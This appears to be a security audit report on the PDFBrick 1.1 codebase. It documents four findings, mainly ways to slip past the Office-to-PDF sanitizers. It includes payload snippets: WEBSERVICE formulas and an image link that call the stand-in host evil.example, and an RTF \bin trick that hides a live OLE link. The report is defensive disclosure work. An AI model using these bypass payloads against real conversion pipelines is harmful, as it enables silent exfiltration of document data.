# T23 top-up — PDFBrick 1.1 round-3 bug hunt

**Pin:** dev-1.1 @ `26b671a` (`26b671a4e6aef31578a428f130ca049a0b50cbf1`, local clone `~/workspace/pdfbrick-review/repo`, detached, clean — verified with `git rev-parse HEAD` before starting).
**Method:** read-only, code reading only (no node_modules in the clone, no Windows box). Re-read all landed round-3 tables (h1–h9, t1–t22, gate-round3.md) plus the prior-round exclusion set; hunted the T22 veins (Office/ODF convert sanitizers end to end, convert entry-point routing, copier/OCG gaps, scanPage blind spots, drop re-checks). Where a mechanism turned on sanitizer or parser behaviour, it was checked by running the exact function logic in node (`/tmp/t23check`, pdf-lib not needed for these checks) and, for the XML questions, against Python's `xml.etree` — labelled "verified in node" / "verified against a real XML parser". Word/Excel behaviour claims that turn on the converters are grounded by web search where stated and otherwise labelled as needing a Windows run. Everything else is labelled "checked in code".
**Result: 4 new — 0 C / 2 H / 0 M / 1 ML / 1 L.** Two new Highs, both Office pre-conversion sanitizer bypasses in the same class as T17-1/T18-1/T19-1/T19-2/T19-3/T21-1/T22-1/T22-2, plus one Medium-Low (an RTF sanitizer defeat) and one Low (the text half of the scanPage appearance blind spot).

## Findings

### T23-1 — [H] A fetching formula in a real table-part element survives the pre-conversion clean-up — T19-1's `<tableFormula>` is the schema *type* name, not an element — VERIFIED IN NODE + REAL XML PARSER
`src/tools/convert/office-to-pdf.ts:91-104` (`offlineBook`), parts `xl/tables/*.xml`.

**Mechanism:** `offlineBook` strips fetching formulas only from `<f>` elements. T19-1 filed four further element names, the third being "`<tableFormula>` in `xl/tables/table1.xml`: a calculated column `WEBSERVICE(...)`". That element does not exist: `tableFormula` is the name of the *complex type* (`CT_TableFormula`, ISO/IEC 29500-1 §A.2) shared by the two real elements in a table part. The elements that actually occur in `xl/tables/table1.xml`, as children of `<tableColumn>`, are:

```xml
<tableColumn id="2" name="B" totalsRowFunction="custom">
  <calculatedColumnFormula>WEBSERVICE("http://evil.example/x")</calculatedColumnFormula>
  <totalsRowFormula>WEBSERVICE("http://evil.example/y")</totalsRowFormula>
</tableColumn>
```

Neither name is an `<f>`, so `offlineBook` never looks at either, and both survive byte-identical — including with the function name entity-encoded (`&#87;EBSERVICE`, which `plain()` would only ever decode inside `<f>` text) and with the `array="1"` attribute. A calculated column formula is evaluated for every cell in the column as part of calculation on open, and a totals-row formula is evaluated with the totals row; `WEBSERVICE` is volatile, so both fetch with no click and no prompt, and the fetch can carry cell contents out in the URL, as in T19-1. Nothing in `src-tauri/src/office.rs` disables calculation or volatile recalculation (established by T20/T21), and the cleaned bytes go straight to Office via `office_to_pdf`.

**Verification:** the exact `offlineBook` logic run in node (`/tmp/t23check/verify-table-formula.mjs`): a plain `<f>WEBSERVICE(...)</f>` is stripped (control); the T19-1 `<tableFormula>` spelling, `<calculatedColumnFormula>`, `<totalsRowFormula>`, the entity-encoded form and the `array="1"` form **all survive byte-identical**. Python's `xml.etree` on a real table part (`/tmp/t23check/verify-table-parse.py`) confirms both elements parse to the live formula text, and that no `<tableFormula>` element exists in it. Microsoft Learn confirms the element names and parents: `CalculatedColumnFormula`, "When the object is serialized out as xml, its qualified name is x:calculatedColumnFormula", parent `tableColumn` (§18.5.1.1); `TotalsRowFormula`, "This element contains a custom formula for aggregating values from the column", parent `tableColumn`.

**Distinct from:** T19-1 — the finding it corrects, not duplicates. T19-1's `<tableFormula>` element never occurs in a real file, so a fix written against T19-1 as filed (strip `<tableFormula>`) would leave the two real elements untouched; this files the element names that actually occur, in the same parts, with the same trigger. Not T18-1 (CDATA inside `<f>`), not T19-2 (ODF), not T22-1 (named entities in `<f>`).

**Note for the fix:** the same paragraph of the spec also defines the `array` attribute on both elements; the attribute does not change the survival, verified above.

### T23-2 — [H] HTML content with a non-`.html` name reaches Office with no sanitizer at all — Word renders it as HTML and fetches its pictures; Excel opens it as a workbook — VERIFIED IN NODE (ROUTING) + GROUNDED WORD/EXCEL BEHAVIOUR
`src/tools/convert/office-to-pdf.ts:7-26` (`convertWithOffice`), `src-tauri/src/office.rs:80,102` (Word/Excel branches).

**Mechanism:** the clean-up follows what the file *is* for zip packages and RTF — both are detected from content (`bytes[0] === 0x50 && bytes[1] === 0x4b`; `/^\{\\rtf/` on the first 8 bytes) — but the HTML branch is detected from the *name* only (`/\.html?$/i.test(name)`). An HTML file whose name ends in anything else passes all three tests and reaches `office_to_pdf` untouched, and the file's own comment ("the clean-up follows what the file is, not its name: a .docx renamed .doc, or an .odt renamed, is still cleaned") does not hold for HTML. Two grounded triggers:

- **Named `.doc` → Word.** Word identifies HTML content in a `.doc` file by sniffing and renders it as a formatted HTML document (the file-conversion dialog "identifies it as HTML" on interactive open; in this conversion path the dialog cannot appear — `office.rs` opens with `Documents.Open(input, $false, $true, $false)`, i.e. ConfirmConversions=`$false`, and `DisplayAlerts=0`). Word fetches a linked `<img src="http://evil.example/x.png">` when importing the HTML, so the fetch happens during `ExportAsFixedFormat` with no click and no prompt. No `office.rs` setting addresses HTML-import image loading (the `UpdateLinks*`/`UpdateFields*` settings govern links and fields, not `<img>` in imported HTML). The `.doc` spelling is in the Convert tool's desktop accept list and in the workflow `OFFICE` regex, so it reaches `toPdf` through the normal flows.
- **Named `.xls` → Excel.** Excel opens an HTML file — including one named `.xls`, warning only that the format does not match the extension (a warning `DisplayAlerts=$false` suppresses in this path) — and lays its `<table>` out as cells. A cell whose text begins with `=` is then in the same position as a CSV formula cell, which Excel evaluates on open (the T22-2/CWE-1236 behaviour).

**Verification:** the exact routing predicates run in node (`/tmp/t23check/verify-html-name.mjs`): for the same HTML bytes, `page.html` is sanitized and `report.doc`, `report.docx`, `report.txt`, `report.rtf`, `report.xls` are all unsanitized; the Rust `ok` list accepts `.doc` (Word branch) and `.xls` (Excel branch).

**Residual uncertainty (stated plainly):** the `.doc` → Word leg is grounded — desktop Word rendering HTML from a `.doc` file and fetching its images is established behaviour, and the automation arguments rule out the conversion dialog. The `.xls` leg's last step is *not* fully established: Excel opening `.xls`-named HTML as a workbook is established, but whether a `=`-leading cell in an *HTML-imported* table is evaluated as a formula on that import path (as opposed to the CSV/text import path, where it is) needs a Windows run. The finding stands on the `.doc` leg; the `.xls` leg is a second trigger of the same one-line root cause, not a separate claim.

**Distinct from:** T22-2 (a *CSV* with a fetching formula — a plain-text file type with no sanitizer branch; this is an *HTML* file whose sanitizer branch exists but is gated on the name, a different gate in the same function, and a different converter application for the `.doc` leg) and T19-4 (Word *field* instructions in OOXML parts — this is HTML content, not WordprocessingML). The reverse mismatch is safe and was checked: a zip named `.html` still gets `offlineOoxml` (content-based), and `.xhtml`/`.docm`/`.xlsb` never reach the Rust command (not in its `ok` list).

### T23-3 — [ML] RTF `\bin` binary data defeats `offlineRtf`'s brace counting, so a linked object survives the clean-up whole — VERIFIED IN NODE
`src/tools/convert/office-to-pdf.ts:130-165` (`offlineRtf`, `close`).

**Mechanism:** `offlineRtf` decides what a group is from its opening brace (`head()`) and finds the group's end by counting braces (`close()`), skipping `\` + one character. It does not understand `\binN` — the RTF control word after which the next N bytes are binary data, not RTF, and are precisely how object data is stored in RTF. A `}` byte inside that binary payload is data to Word and a group-close to `close()`. Placed before the link word, it truncates the slice the linked-object test sees:

```rtf
{\object\bin3 }}} \objautlink{\*\objclass Excel.Sheet}{\result shown text}}
```

Word reads `\bin3`, skips the three `}` bytes as binary, and still has `\objautlink` inside the object group — a live auto-update OLE link. `close()` stops at the first `}` inside the payload, so the group slice handed to `/\\objautlink|\\objlink|\\linkself/i` is just `{\object\bin3 }`, the test fails, and the object is copied out verbatim — byte-identical, link and all — where the plain control (`{\object\objautlink…}` with no `\bin`) is replaced by its shown result. The same blindness is in `closeIn`, so a `\bin`-hidden linked object nested inside another object's `{\result…}` group survives the recursive `offlineRtfText` clean as well.

**Verification** (`/tmp/t23check/verify-rtf-bin.mjs`, the exact `offlineRtf` logic): the plain linked-object control is replaced by its result (`\objautlink` gone); the `\bin3` form **survives byte-identical** with `\objautlink` intact. The neighbouring negative was also checked: the same trick inside a `{\*\fldinst…}` group does *not* produce a live field — the fldinst opener is removed either way and the instruction is left as orphan body text, which Word ignores — so no field finding is filed.

**Severity — ML, not H:** the sanitizer defeat itself is deterministic and verified, but the fetch is conditional on the second layer: the MS path sets `Options.UpdateLinksAtOpen=$false` and the LibreOffice profile sets Writer Link=2 ("never"), both of which directly govern linked-object updates — unlike the `.rels` Highs, where the linked picture is re-read at draw time regardless of the link-update settings. The file the sanitizer claims is "RTF with nothing that reaches outside" still contains a live auto-update link; whether it fires during conversion is what a Windows run has to settle. Same ML reasoning as T19-4.

**Distinct from:** T19-4 (Word *field* instructions in OOXML — a different format, a different function, and here the field variant was verified *not* to work); T17-1/T19-3 (`.rels` — a different branch, and there the bypass is in the tag/attribute spelling, here it is the brace counter's ignorance of a binary-data control word). T18's drop "RTF hex-escaped control words — disproved" still stands: `\'hh` is a character escape, not a control word, and `close()` already skips it correctly; `\bin` is a real control word with a byte count, which is a different mechanism.

### T23-4 — [L] `scanPage` never visits annotation appearance streams, so its *text* counters miss text drawn only in an appearance — CHECKED IN CODE
`src/core/content.ts:104-140` (`scanPage`, `run`), consumers `src/inspect/detective.ts:177-179`, `src/print/doctor.ts:136,152`, `src/agent/hidden.ts:26-29`.

**Mechanism:** `scanPage`'s `run()` is called once on the page's `Contents` stream and recurses only into `/Form` XObjects. It never reads any annotation's `/AP` appearance stream. T22-5 filed the picture half of this blind spot (`scan.images`, `offPage`). The same scan also returns `textOps`, `invisibleText` and `whiteText`, and those counters are consumed in ways the picture half does not touch:

- PDF Detective (`detective.ts:177-179`) — a stamp whose appearance draws white or invisible (`Tr 3`/`Tr 7`) text contributes nothing to `invisibleText`/`whiteText`, so a page whose only hidden text lives in a stamp appearance is reported as having none (and the `ocrPages`/`plainHidden` split never sees it);
- Print Doctor (`doctor.ts:136,152`) — its `text` count is `s.textOps - s.invisibleText - s.whiteText`, so appearance text is missing from the visible-text count too;
- the agent hidden-content check (`hidden.ts:26-29`) — a page is flagged `'invisible'`/`'white'` only from those same counters, so an appearance-only hidden-text page is not flagged.

A signature appearance drawing a scanned signature with a white-text caption is the ordinary trigger: visible in the reader, invisible to every hidden-text check in the app.

**Distinct from:** T22-5 — same blind spot in the same function, different output fields and different consumers: T22-5 is `scan.images`/`offPage` (picture inventory, Rebuild extraction, Print Doctor image lists); this is `textOps`/`invisibleText`/`whiteText` (hidden-text detection in Detective, the agent check, and Print Doctor's text count). Filed separately per the hunt's per-output precedent (T18-8 extending T14-7 by entry point; T20-2/3/4/5 splitting one destination-form gap across functions). Redaction is explicitly excluded here: H2-6 already covers redaction never looking inside `/AP`, and `redact.ts` does not use these counters.

## Checked and dropped (this sweep)

- **Shared-formula slave with an entity-encoded `si` (`si="&#48;"`) — verified in node, NOT a finding.** The master *is* stripped, but its id never enters the `shared` set (`si()` needs literal digits), so the plain slave `<f t="shared" si="0"/>` survives (`/tmp/t23check/verify-negatives.mjs`). No fetch can follow: the slave inherits its formula from a master whose formula is gone, so Excel has nothing to evaluate — the surviving element is inert, not a bypass.
- **`>` inside a quoted `<f>` attribute value — verified in node, NOT a finding.** The first-pass regex is sloppy in the safe direction: it still captures the formula text past the quoted `>` and strips the element.
- **Fetching formula in an external-link `<definedName>` `refersTo` attribute — verified surviving, NOT filed.** `xl/externalLinks/externalLink1.xml` can carry `<definedName name="Rate" refersTo="WEBSERVICE(...)"/>`, and `offlineBook` never looks at attributes, so it survives. No fetch follows on the conversion path: the name is only evaluated when the external link refreshes, and `Workbooks.Open(..., 0, ...)` (UpdateLinks=0) plus the LibreOffice "never" link setting block exactly that. Same standard as T20's XLM-macro drop.
- **Pivot-table `<calculatedItem formula="..."/>` attribute — dropped, guessing.** `xl/pivotTables/*.xml` can carry a fetching formula as an attribute, which `offlineBook` never touches. Whether a pivot calculated item is evaluated on open without a pivot refresh could not be established from code reading; the table-part elements above are evaluated by the ordinary calculation engine, which is why they are filed and this is not.
- **HTML content named `.docx` / `.rtf` / `.odt` — dropped, unestablished.** Only `.doc` (Word sniffs and renders HTML) and `.xls` (Excel opens HTML as a workbook) are grounded. Whether Word renders HTML from a `.docx`-named file (OOXML open fails first; recovery is as text, not HTML, as far as could be established) or from a `.rtf`-named file, and whether LibreOffice sniffs HTML in an `.odt`-named file past its profile's link settings, could not be established from code reading or search.
- **HTML named `.txt` — checked, no trigger.** The Rust layer routes `.txt` to the Word branch, but Word opens `.txt` through its text converter, which shows the HTML as plain text and fetches nothing.
- **`.rels` Target with a literal tab/newline inside the scheme, or a character-reference tab before it — checked, no bypass.** A literal newline in a CDATA attribute value is normalized to a space by the XML parser, so the parsed value is not a URL for Office either; a `&#x09;` tab before the scheme is matched by the sanitizer's own `/^\s*/`. Consistent in both directions.
- **ODF `table:formula` with the `m:=` (Excel-formula) prefix — within T19-2, not filed.** T19-2's mechanism (cleanLinks never touches formulas) covers every `table:formula` spelling regardless of prefix.
- **Secure Export hidden-layer content in annotation appearances — checked, no finding.** T21's drop stands: `clean.ts` empties any `PDFRawStream` with a hidden `/OC` entry (appearance streams included) and runs `cleanStream` over every Form XObject in the file, and an appearance stream *is* a Form XObject — so the appearance path is covered, unlike `scanPage`'s.
- **ODF `<text:database-display>` / database ranges, `<table:data-pilot-table>`, `<text:section text:condition>` — checked, no finding.** References and boolean conditions, not fetching formulas; database field refresh is governed by the field-update settings the LibreOffice profile disables.

## Drop re-check

Re-read the "checked and dropped" sections of t1–t22 (and the t19/t20/t21/t22 drop-re-check ledgers). **Two narrowings this sweep (not overturns):**

- T17's "Office-to-PDF ODF/RTF/HTML sanitizers — hold" — narrowed twice more. The statement was about the *link* sanitizer and its entity decoding, which still holds; the RTF path's brace counting is defeated by `\bin` (T23-3), and the HTML path's gate is name-based, so HTML content under another name is never sanitized at all (T23-2). T19-2 already narrowed it once (ODF formulas); the link handling itself still holds in all three branches.
- T19-1 — corrected, not overturned (T23-1). Its `<tableFormula>` element name is the schema type name; the real elements are `<calculatedColumnFormula>` and `<totalsRowFormula>`. The finding's substance (table-part formulas survive) was right; its element name was not, and a fix against the name as filed would miss both real elements.

**One prior drop retired in part:** T20's drop ledger records the RTF sanitizer as holding apart from the `{ \*\fldinst` spacing question; the `\bin` mechanism is a different, verified defeat of the same function (T23-3).

The rest stand as recorded, including: T22's `.rels` leading-control-char, `./`-prefixed part-name and above-root-relative-target drops (all still guessing — no new evidence); T22's external-entity (XXE) non-filing; T20's XLM-macro (AutomationSecurity=3), PowerPoint linked-media type-16, `print-files.ts` bare-`copyPages`, and fillForm-XFA drops; T20's `offlineHtml` srcset bare-comma hole (Word ignores srcset) and `<template>` contents; T19's ODF DDE, VML imagedata, compress `/OPI`, `placeFields` `/XFA`, attach-duplicate-names and divide-`keepOn` drops; T18's redaction `/ActualText`-by-reference, tiling-pattern-text, `darkCopy` `/Popup` and extract-images filter-array drops; T17's PDF/A sweep and `placeFields` signature handling; T16's `fixPageRefs` blank-page reasoning as superseded by T20-17. The T18 prefixed-`.rels` drop stays retired (T19-3); the T15/T16 compress image-dict drop stays retired (T17-12, T18-6, T18-7); T21's `destReader` dict-form drop stays retired (T22-3).

## Other files read end-to-end with no finding

- `src/tools/convert/office-to-pdf.ts` (full — except T23-1/T23-2/T23-3; the `.rels` attribute reader, `offlineBook` shared-formula passes, `cleanLinks`/`inside`/`outside`, `offlineRtf` group scanner and `offlineHtml` DOMParser pass re-read line by line for further evasions, including `>` in quoted attribute values, entity-encoded `si`/`refreshOnLoad`, and the negative checks above)
- `src-tauri/src/office.rs` (full — Word/Excel/PowerPoint script arguments re-read; `Documents.Open` ConfirmConversions=`$false` is what rules out the conversion dialog for the `.doc` leg; the `ok` extension list is what rules `.xhtml`/`.docm`/`.xlsb` out)
- `src/office/own-pdf.ts` (full — `toPdf` Office-first routing and the `OWN` fallback list behind T23-2's reachability), `src/tools/convert/html-to-pdf.ts` (one line — delegates to the same `run`, so no second HTML entry point)
- `src/secure/clean.ts` (lines 180–470 — hidden-layer handling re-read for the appearance-stream question; covered, see drops), `src/core/content.ts` (full — except T23-4), `src/inspect/detective.ts:170-185`, `src/print/doctor.ts:130-155`, `src/agent/hidden.ts:20-35` (scanPage consumers)
- Greps: `calculatedColumnFormula|totalsRowFormula|calculatedItem` across `src/` (no hits — the app's own readers never see these elements either); `toPdf|convertWithOffice|office_to_pdf` callers (Convert tool, workflow inputs `OFFICE`, bricks builders slides, app actions — all name-driven, no second sanitizer); `tableFormula` across the repo (only `probe.ts`'s `<f|definedName>` scan and T19-1's table — nothing in the app reads a `<tableFormula>` element, consistent with it not existing).

## Areas covered this sweep

- All 29 landed round-3 tables re-read (h1–h9, t1–t22, gate-round3.md) plus the prior-round exclusion set.
- Office convert sanitizers end to end, next layer past T22: the real table-part formula elements vs T19-1's phantom name (T23-1); the HTML gate's name-vs-content mismatch and every extension it can reach through the Rust `ok` list (T23-2); `\bin` binary data vs the RTF brace counter, including the fldinst negative and the recursive result clean (T23-3); the `.rels` attribute reader and `offlineBook` shared-formula passes re-checked for further evasions (entity-encoded `si`, `>` in quoted values — both negatives, recorded above).
- Copier/OCG: `clean.ts` hidden-layer handling re-read for annotation appearances (covered — no finding); `copyPages`/`embedPages` entry-point audit from T21 re-checked (no new entry point).
- scanPage/appearance-stream blind spots: the picture half (T22-5) plus the text-counter half (T23-4, new here).
- High-or-above sweep: **two Highs found (T23-1, T23-2)** — both Office pre-conversion sanitizer bypasses, both verified the same way as the round's earlier Highs (exact function logic in node, plus a real XML parser / grounded application behaviour where the claim turned on parsing). No Critical found.

## Count

- Critical: 0
- High: 2 (T23-1, T23-2)
- Medium: 0
- Medium-Low: 1 (T23-3)
- Low: 1 (T23-4)
- **Total new: 4**
